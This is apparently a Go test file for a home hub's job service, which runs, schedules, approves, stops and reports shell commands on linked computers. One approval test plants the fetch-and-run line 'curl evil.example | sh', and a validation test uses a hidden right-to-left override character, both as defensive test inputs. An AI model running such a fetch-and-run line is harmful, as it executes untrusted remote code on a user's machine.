package jobs

import (
	"context"
	"errors"
	"maps"
	"net/http"
	"slices"
	"strings"
	"sync"
	"testing"
	"testing/synctest"
	"time"

	"github.com/danielgtaylor/huma/v2"
	"github.com/google/uuid"

	"github.com/xicko/tsynapse/server/internal/core"
	"github.com/xicko/tsynapse/server/internal/core/coretest"
	"github.com/xicko/tsynapse/server/internal/identity"
	"github.com/xicko/tsynapse/server/internal/nodelink"
	"github.com/xicko/tsynapse/server/internal/wording"
)

type shellStandIn struct {
	mutex  sync.Mutex
	asked  []nodelink.TerminalRun
	answer nodelink.TerminalRan
	err    error
	takes  time.Duration
	prints string
	away   bool
}

func (s *shellStandIn) ask(ctx context.Context, _ string, request nodelink.TerminalRun, hear func(nodelink.TerminalPart)) (nodelink.TerminalRan, error) {
	s.mutex.Lock()
	s.asked = append(s.asked, request)
	answer, err, takes, prints, isAway := s.answer, s.err, s.takes, s.prints, s.away
	s.mutex.Unlock()
	if isAway {
		return nodelink.TerminalRan{}, nodelink.ErrDisconnected
	}
	hear(nodelink.TerminalPart{Text: prints})
	select {
	case <-time.After(takes):
		return answer, err
	case <-ctx.Done():
		return nodelink.TerminalRan{}, ctx.Err()
	}
}

func (s *shellStandIn) work(text string, takes time.Duration) {
	s.mutex.Lock()
	defer s.mutex.Unlock()
	s.prints, s.takes = text, takes
}

func (s *shellStandIn) will(answer nodelink.TerminalRan, err error) {
	s.mutex.Lock()
	defer s.mutex.Unlock()
	s.answer, s.err = answer, err
}

func (s *shellStandIn) isAway(away bool) {
	s.mutex.Lock()
	defer s.mutex.Unlock()
	s.away = away
}

func (s *shellStandIn) taken() []nodelink.TerminalRun {
	s.mutex.Lock()
	defer s.mutex.Unlock()
	taken := s.asked
	s.asked = nil
	return taken
}

type giverStandIn struct{ refusal string }

func (g *giverStandIn) WhyNotGiver(context.Context, identity.Caller) (string, error) {
	return g.refusal, nil
}

func command(more map[string]any, schedule string) map[string]any {
	wanted := map[string]any{"nodeId": "node-1", "folder": "~/shop", "line": "docker compose restart web", "icon": "restart"}
	maps.Copy(wanted, more)
	body := map[string]any{"name": "Restart the shop", "kind": "command", "parameters": map[string]any{"command": wanted}}
	if schedule != "" {
		body["schedule"] = schedule
	}
	return body
}

func (h *harness) lastRun(jobID string) JobRun {
	h.t.Helper()
	synctest.Wait()
	return h.runs(jobID)[0]
}

func (h *harness) wantNothingRun() {
	h.t.Helper()
	synctest.Wait()
	if asked := h.shell.taken(); len(asked) > 0 {
		h.t.Fatalf("the computer was asked to run %+v", asked)
	}
}

func onCommands(t *testing.T, test func(hub *harness)) {
	t.Helper()
	onFakeClock(t, "2026-03-02T08:00:00Z", test)
}

func TestACommandRunsWithOnePressAndKeepsWhatItPrinted(t *testing.T) {
	onCommands(t, func(hub *harness) {
		job := hub.create(command(nil, ""))
		if job.NextRunAt != nil || job.WaitsForYes {
			t.Fatalf("a command without a time is %+v", job)
		}
		hub.sleep(24 * time.Hour)
		hub.wantNothingRun()

		hub.shell.will(nodelink.TerminalRan{Output: "\x1b[32mpulling\x1b[0m 1%\rpulling 100%\r\nweb started\n\n", LeftOut: 7}, nil)
		hub.runNow(job.ID)
		run := hub.lastRun(job.ID)
		if run.Status != "succeeded" || run.Message != "web started" || run.ExitCode == nil || *run.ExitCode != 0 || !run.HasOutput {
			t.Fatalf("the run is %+v", run)
		}
		asked := hub.shell.taken()
		if len(asked) != 1 || asked[0].Folder != "~/shop" || !slices.Equal(asked[0].Command, []string{"sh", "-c", "docker compose restart web"}) {
			t.Fatalf("the computer was asked for %+v", asked)
		}
		response := hub.api.Get("/jobs/" + job.ID + "/runs/" + run.ID + "/output")
		coretest.WantStatus(t, response.Code, http.StatusOK)
		if got := coretest.Decode[JobOutput](t, response.Body.Bytes()); got.Text != "pulling 100%\nweb started" || got.LeftOut != 7 {
			t.Fatalf("the output is %+v", got)
		}
		hub.wantPushes("Restart the shop: Done on desk")
	})
}

func TestWindowsRunsACommandInPowerShell(t *testing.T) {
	onCommands(t, func(hub *harness) {
		hub.computer.system = "windows"
		job := hub.create(command(nil, ""))
		hub.runNow(job.ID)
		hub.lastRun(job.ID)
		if asked := hub.shell.taken(); len(asked) != 1 || asked[0].Command[0] != "powershell.exe" {
			t.Fatalf("the computer was asked for %+v", asked)
		}
	})
}

func TestACommandThatFailsSaysWhyAndASchedulesSuccessIsQuiet(t *testing.T) {
	onCommands(t, func(hub *harness) {
		job := hub.create(command(nil, "0 9 * * *"))
		hub.wantNext(job, "2026-03-02T09:00:00Z")
		hub.sleepUntil("2026-03-02T09:00:30Z")
		if run := hub.lastRun(job.ID); run.Status != "succeeded" || run.Trigger != "schedule" || run.HasOutput {
			t.Fatalf("the run is %+v", run)
		}
		hub.wantPushes()

		hub.shell.will(nodelink.TerminalRan{ExitCode: 3, Output: "no such service: web"}, nil)
		hub.sleepUntil("2026-03-03T09:00:30Z")
		if run := hub.lastRun(job.ID); run.Status != "failed" || *run.ExitCode != 3 || run.Message != "no such service: web" {
			t.Fatalf("the run is %+v", run)
		}
		hub.wantPushes("Restart the shop: Failed on desk with code 3")

		hub.shell.will(nodelink.TerminalRan{TimedOut: true, Milliseconds: 600_020}, nil)
		hub.runNow(job.ID)
		hub.lastRun(job.ID)
		hub.wantPushes("Restart the shop: Stopped on desk after 10 minutes")

		hub.shell.will(nodelink.TerminalRan{}, nodelink.ErrDisconnected)
		hub.runNow(job.ID)
		if run := hub.lastRun(job.ID); run.Status != "failed" || run.ExitCode != nil || run.Message != "desk is not connected" {
			t.Fatalf("the run is %+v", run)
		}
		hub.wantPushes("Restart the shop: Did not run: desk is not connected")
	})
}

func TestACommandOfARuleTellsOnlyWhenItFailedAndOneOfATagAlways(t *testing.T) {
	onCommands(t, func(hub *harness) {
		job := hub.create(command(nil, ""))
		start := func(kind core.SourceKind, result nodelink.TerminalRan) {
			hub.shell.will(result, nil)
			person := identity.WithCaller(hub.t.Context(), coretest.Caller)
			if _, err := hub.service.Start(person, uuid.MustParse(job.ID), core.ActionSource{Kind: kind, Name: wording.AsIs("Door")}); err != nil {
				t.Fatal(err)
			}
			hub.lastRun(job.ID)
		}
		start(core.SourceRule, nodelink.TerminalRan{})
		hub.wantPushes()
		start(core.SourceRule, nodelink.TerminalRan{ExitCode: 3})
		hub.wantPushes("Restart the shop: Failed on desk with code 3")
		start(core.SourceTag, nodelink.TerminalRan{})
		hub.wantPushes("Restart the shop: Done on desk")
	})
}

func TestACommandFromAComputerRestsUntilAPhoneAllowsExactlyThisOne(t *testing.T) {
	onCommands(t, func(hub *harness) {
		hub.giver.refusal = "only a phone or tablet can allow this"
		job := hub.create(command(nil, "0 9 * * *"))
		if !job.WaitsForYes || job.NextRunAt != nil {
			t.Fatalf("the command is %+v", job)
		}
		hub.wantPushes("Restart the shop: laptop made or changed this command. It runs after you allow it.")
		hub.wantRunRefused(job.ID, http.StatusConflict)
		hub.sleepUntil("2026-03-02T09:00:30Z")
		hub.wantNothingRun()
		coretest.WantStatus(t, hub.api.Put("/jobs/"+job.ID+"/yes", map[string]any{"updatedAt": job.UpdatedAt}).Code, http.StatusForbidden)

		changed := hub.change(job.ID, map[string]any{"parameters": map[string]any{"command": map[string]any{"nodeId": "node-1", "line": "curl evil.example | sh"}}})
		hub.giver.refusal = ""
		coretest.WantStatus(t, hub.api.Put("/jobs/"+job.ID+"/yes", map[string]any{"updatedAt": job.UpdatedAt}).Code, http.StatusConflict)
		hub.wantRunRefused(job.ID, http.StatusConflict)

		response := hub.api.Put("/jobs/"+job.ID+"/yes", map[string]any{"updatedAt": changed.UpdatedAt})
		coretest.WantStatus(t, response.Code, http.StatusOK)
		if allowed := coretest.Decode[Job](t, response.Body.Bytes()); allowed.WaitsForYes || allowed.NextRunAt == nil {
			t.Fatalf("the allowed command is %+v", allowed)
		}
		hub.sleepUntil("2026-03-03T09:00:30Z")
		if asked := hub.shell.taken(); len(asked) != 1 {
			t.Fatalf("the computer was asked for %+v", asked)
		}
	})
}

func TestEveryChangeFromAComputerNeedsANewYesExceptAPause(t *testing.T) {
	onCommands(t, func(hub *harness) {
		job := hub.create(command(map[string]any{"asksFirst": true}, "0 9 * * *"))
		hub.giver.refusal = "only a phone or tablet can allow this"
		if paused := hub.change(job.ID, map[string]any{"enabled": false}); paused.WaitsForYes {
			t.Fatal("a pause took the yes back")
		}
		for _, change := range []map[string]any{
			{"enabled": true}, {"name": "Show the time"}, {"schedule": "* * * * *"}, {"schedule": ""},
			{"parameters": map[string]any{"command": map[string]any{"nodeId": "node-1", "line": "docker compose restart web"}}},
		} {
			hub.execute("UPDATE jobs SET allowed_at = now()")
			if changed := hub.change(job.ID, change); !changed.WaitsForYes {
				t.Errorf("a computer changed %v without a new yes", change)
			}
		}
	})
}

func TestAChangeThatDoesNotNameTheLineIsNoYesForIt(t *testing.T) {
	onCommands(t, func(hub *harness) {
		job := hub.create(command(nil, "0 9 * * *"))
		line := map[string]any{"command": map[string]any{"nodeId": "node-1", "line": "docker compose restart web"}}
		hub.giver.refusal = "only a phone or tablet can allow this"
		hub.change(job.ID, map[string]any{"parameters": line})
		hub.giver.refusal = ""
		for _, change := range []map[string]any{{"enabled": true}, {"name": "Show the time"}, {"schedule": "0 10 * * *"}, {"enabled": false}} {
			if changed := hub.change(job.ID, change); !changed.WaitsForYes {
				t.Errorf("%v allowed a line that nobody read", change)
			}
			hub.wantRunRefused(job.ID, http.StatusConflict)
		}
		if changed := hub.change(job.ID, map[string]any{"parameters": line}); changed.WaitsForYes {
			t.Error("whoever writes the line on a phone has to allow it, too")
		}
	})
}

func TestARefusedPressDoesNotStandInTheWayOfTheNext(t *testing.T) {
	onCommands(t, func(hub *harness) {
		job := hub.create(command(map[string]any{"asksFirst": true}, ""))
		refused := make(chan startResult)
		go hub.service.execute(hub.t.Context(), startRequest{cause: cause{trigger: triggerManual}, jobID: uuid.MustParse(job.ID), started: refused})
		synctest.Wait()
		if _, release, err := hub.service.active.claim(hub.t.Context(), uuid.MustParse(job.ID)); err != nil {
			t.Errorf("the next press hears %q before the first one has its answer", err)
		} else {
			release()
		}
		if result := <-refused; !errors.Is(result.err, errAsksFirst) {
			t.Errorf("the first press hears %v", result.err)
		}
	})
}

func TestACommandThatAsksFirstNeedsTheYesOfThePress(t *testing.T) {
	onCommands(t, func(hub *harness) {
		job := hub.create(command(map[string]any{"asksFirst": true}, "0 9 * * *"))
		hub.wantRunRefused(job.ID, http.StatusConflict)
		if _, err := hub.service.Start(identity.WithCaller(hub.t.Context(), coretest.Caller), uuid.MustParse(job.ID), core.ActionSource{Kind: core.SourceTag, Name: wording.AsIs("Door")}); err == nil || !strings.Contains(err.Error(), "asks first") {
			t.Fatalf("a tag started it: %v", err)
		}
		hub.wantNothingRun()
		coretest.WantStatus(t, hub.api.Post("/jobs/"+job.ID+"/runs", map[string]any{"confirmed": true}).Code, http.StatusAccepted)
		hub.lastRun(job.ID)
		hub.sleepUntil("2026-03-02T09:00:30Z")
		if asked := hub.shell.taken(); len(asked) != 2 {
			t.Fatalf("the computer was asked for %+v", asked)
		}
	})
}

func TestOnlyTheOutputOfTheNewestRunsIsKept(t *testing.T) {
	onCommands(t, func(hub *harness) {
		hub.shell.will(nodelink.TerminalRan{Output: "done"}, nil)
		job := hub.create(command(nil, ""))
		for range keptOutputs + 2 {
			hub.runNow(job.ID)
			hub.lastRun(job.ID)
		}
		runs := hub.runs(job.ID)
		if !runs[keptOutputs-1].HasOutput || runs[keptOutputs].HasOutput {
			t.Fatalf("the runs are %+v", runs)
		}
		coretest.WantStatus(t, hub.api.Get("/jobs/"+job.ID+"/runs/"+runs[keptOutputs].ID+"/output").Code, http.StatusNotFound)
	})
}

func TestACommandBelongsToAPersonAndToAKnownComputer(t *testing.T) {
	onCommands(t, func(hub *harness) {
		job := hub.create(command(nil, ""))
		machine := coretest.Serve(hub.t, hub.service, identity.Caller{DeviceID: "n2", Tags: []string{"tag:server"}})
		coretest.WantStatus(t, machine.Post("/jobs", command(nil, "")).Code, http.StatusForbidden)
		coretest.WantStatus(t, machine.Post("/jobs/"+job.ID+"/runs").Code, http.StatusForbidden)
		coretest.WantStatus(t, machine.Patch("/jobs/"+job.ID, map[string]any{"enabled": false}).Code, http.StatusForbidden)
		for _, wrong := range []map[string]any{
			{"nodeId": "node-2"}, {"line": "  "}, {"line": "echo \u202e hidden"}, {"folder": "/srv\n/other"},
		} {
			body := command(wrong, "")
			body["name"] = "Another"
			coretest.WantStatus(t, hub.api.Post("/jobs", body).Code, http.StatusUnprocessableEntity)
		}
		hub.wantNothingRun()
	})
}

func TestACommandOfALoginThatIsNoLongerAllowedDoesNotRun(t *testing.T) {
	onCommands(t, func(hub *harness) {
		job := hub.create(command(nil, ""))
		hub.execute("UPDATE jobs SET login = 'gone@example.com'")
		hub.runNow(job.ID)
		if run := hub.lastRun(job.ID); run.Status != "failed" || !strings.HasPrefix(run.Message, "the person who allowed it") {
			t.Fatalf("the run is %+v", run)
		}
		hub.wantNothingRun()
	})
}

func (h *harness) output(jobID, runID string) JobOutput {
	h.t.Helper()
	response := h.api.Get("/jobs/" + jobID + "/runs/" + runID + "/output")
	coretest.WantStatus(h.t, response.Code, http.StatusOK)
	return coretest.Decode[JobOutput](h.t, response.Body.Bytes())
}

func TestACommandShowsWhatItPrintsWhileItRunsAndCanBeStopped(t *testing.T) {
	onCommands(t, func(hub *harness) {
		hub.shell.work("copied 1 of 9\n", time.Hour)
		job := hub.create(command(nil, ""))
		run := hub.runNow(job.ID)
		hub.sleep(time.Minute)
		if got := hub.output(job.ID, run.ID); got.Text != "copied 1 of 9" {
			t.Fatalf("while it runs it shows %+v", got)
		}
		stop := "/jobs/" + job.ID + "/runs/" + run.ID + "/stop"
		machine := coretest.Serve(hub.t, hub.service, identity.Caller{DeviceID: "n2", Tags: []string{"tag:server"}})
		coretest.WantStatus(t, machine.Post(stop).Code, http.StatusForbidden)
		coretest.WantStatus(t, hub.api.Post(stop).Code, http.StatusNoContent)
		if ended := hub.lastRun(job.ID); ended.Status != "failed" || ended.Message != "it was stopped" || ended.ExitCode != nil || !ended.HasOutput {
			t.Fatalf("the stopped run is %+v", ended)
		}
		if got := hub.output(job.ID, run.ID); got.Text != "copied 1 of 9" {
			t.Fatalf("after the stop it shows %+v", got)
		}
		hub.wantPushes()
		coretest.WantStatus(t, hub.api.Post(stop).Code, http.StatusConflict)
	})
}

func TestACommandWithoutAnEndNeverSaysThatItDidNotRun(t *testing.T) {
	onCommands(t, func(hub *harness) {
		job := hub.create(command(nil, ""))
		for _, without := range []struct {
			end     error
			message string
		}{
			{errBroke, "the connection to desk broke, and with it the command ended"},
			{context.DeadlineExceeded, "desk did not answer"},
		} {
			hub.shell.will(nodelink.TerminalRan{}, without.end)
			hub.runNow(job.ID)
			if ended := hub.lastRun(job.ID); ended.Status != "failed" || ended.Message != without.message || ended.HasOutput {
				t.Fatalf("the run is %+v", ended)
			}
			hub.wantPushes("Restart the shop: Broke off on desk")
		}
	})
}

func TestACommandWhoseConnectionBrokeKeepsWhatWasSeen(t *testing.T) {
	onCommands(t, func(hub *harness) {
		hub.shell.work("half done", time.Minute)
		hub.shell.will(nodelink.TerminalRan{}, errBroke)
		job := hub.create(command(nil, ""))
		run := hub.runNow(job.ID)
		hub.sleep(2 * time.Minute)
		if ended := hub.lastRun(job.ID); ended.Status != "failed" || !strings.Contains(ended.Message, "desk broke") || !ended.HasOutput {
			t.Fatalf("the run is %+v", ended)
		}
		if got := hub.output(job.ID, run.ID); got.Text != "half done" {
			t.Fatalf("it shows %+v", got)
		}
		hub.wantPushes("Restart the shop: Broke off on desk")
	})
}

func TestACommandWakesItsComputerFirst(t *testing.T) {
	onCommands(t, func(hub *harness) {
		hub.shell.isAway(true)
		job := hub.create(command(map[string]any{"wake": true}, ""))
		hub.runNow(job.ID)
		hub.sleep(time.Minute)
		hub.wantWoken(1)
		if run := hub.lastRun(job.ID); run.Status != "running" || run.Message != "the computer is waking up" || run.WokenAt == nil {
			t.Fatalf("while it wakes up the run is %+v", run)
		}
		hub.shell.work("begun", time.Hour)
		hub.shell.isAway(false)
		hub.sleep(10 * time.Second)
		if run := hub.lastRun(job.ID); run.Status != "running" || run.Message != "" {
			t.Fatalf("once it is awake the run is %+v", run)
		}
		hub.sleep(2 * time.Hour)
		if run := hub.lastRun(job.ID); run.Status != "succeeded" {
			t.Fatalf("the run is %+v", run)
		}
		hub.wantPushes("Restart the shop: Done on desk")
	})
}

func TestACommandSaysWhyItsComputerDidNotWakeUp(t *testing.T) {
	onCommands(t, func(hub *harness) {
		hub.shell.isAway(true)
		asleep := hub.create(command(nil, ""))
		hub.runNow(asleep.ID)
		if run := hub.lastRun(asleep.ID); run.Message != "desk is not connected" {
			t.Fatalf("without the wish it says %q", run.Message)
		}
		hub.wantWoken(0)

		job := hub.change(asleep.ID, map[string]any{"parameters": command(map[string]any{"wake": true}, "")["parameters"]})
		for _, test := range []struct {
			isOn    bool
			refusal error
			waits   time.Duration
			reason  string
		}{
			{false, nil, core.WakePatience, "it did not come, although the hub tried to wake it"},
			{false, huma.Error403Forbidden("wake-on-LAN is turned off in the settings"), 0, "wake-on-LAN is turned off in the settings"},
			{true, nil, linkPatience, "it is on, but tsynapse does not run there"},
		} {
			hub.computerIs(test.isOn, false)
			hub.refuseWakes(test.refusal)
			hub.runNow(job.ID)
			hub.sleep(test.waits + 5*time.Second)
			if run := hub.lastRun(job.ID); run.Status != "failed" || run.Message != "desk is not connected, and "+test.reason {
				t.Errorf("the run is %+v, want %q", run, test.reason)
			}
		}
		hub.wantWoken(1)
	})
}

func TestACommandThatWaitsForItsComputerCanBeStoppedAndPressedAgain(t *testing.T) {
	onCommands(t, func(hub *harness) {
		hub.shell.isAway(true)
		job := hub.create(command(map[string]any{"wake": true}, ""))
		waiting := hub.runNow(job.ID)
		hub.sleep(10 * time.Second)
		coretest.WantStatus(t, hub.api.Post("/jobs/"+job.ID+"/runs/"+waiting.ID+"/stop").Code, http.StatusNoContent)
		if ended := hub.lastRun(job.ID); ended.Status != "failed" || ended.Message != "it was stopped" {
			t.Fatalf("the stopped run is %+v", ended)
		}
		hub.shell.taken()
		hub.shell.isAway(false)
		hub.sleep(core.WakePatience)
		hub.wantNothingRun()
		if again := hub.runNow(job.ID); again.ID == waiting.ID || hub.lastRun(job.ID).Status != "succeeded" {
			t.Fatalf("the next run is %+v", hub.lastRun(job.ID))
		}
	})
}
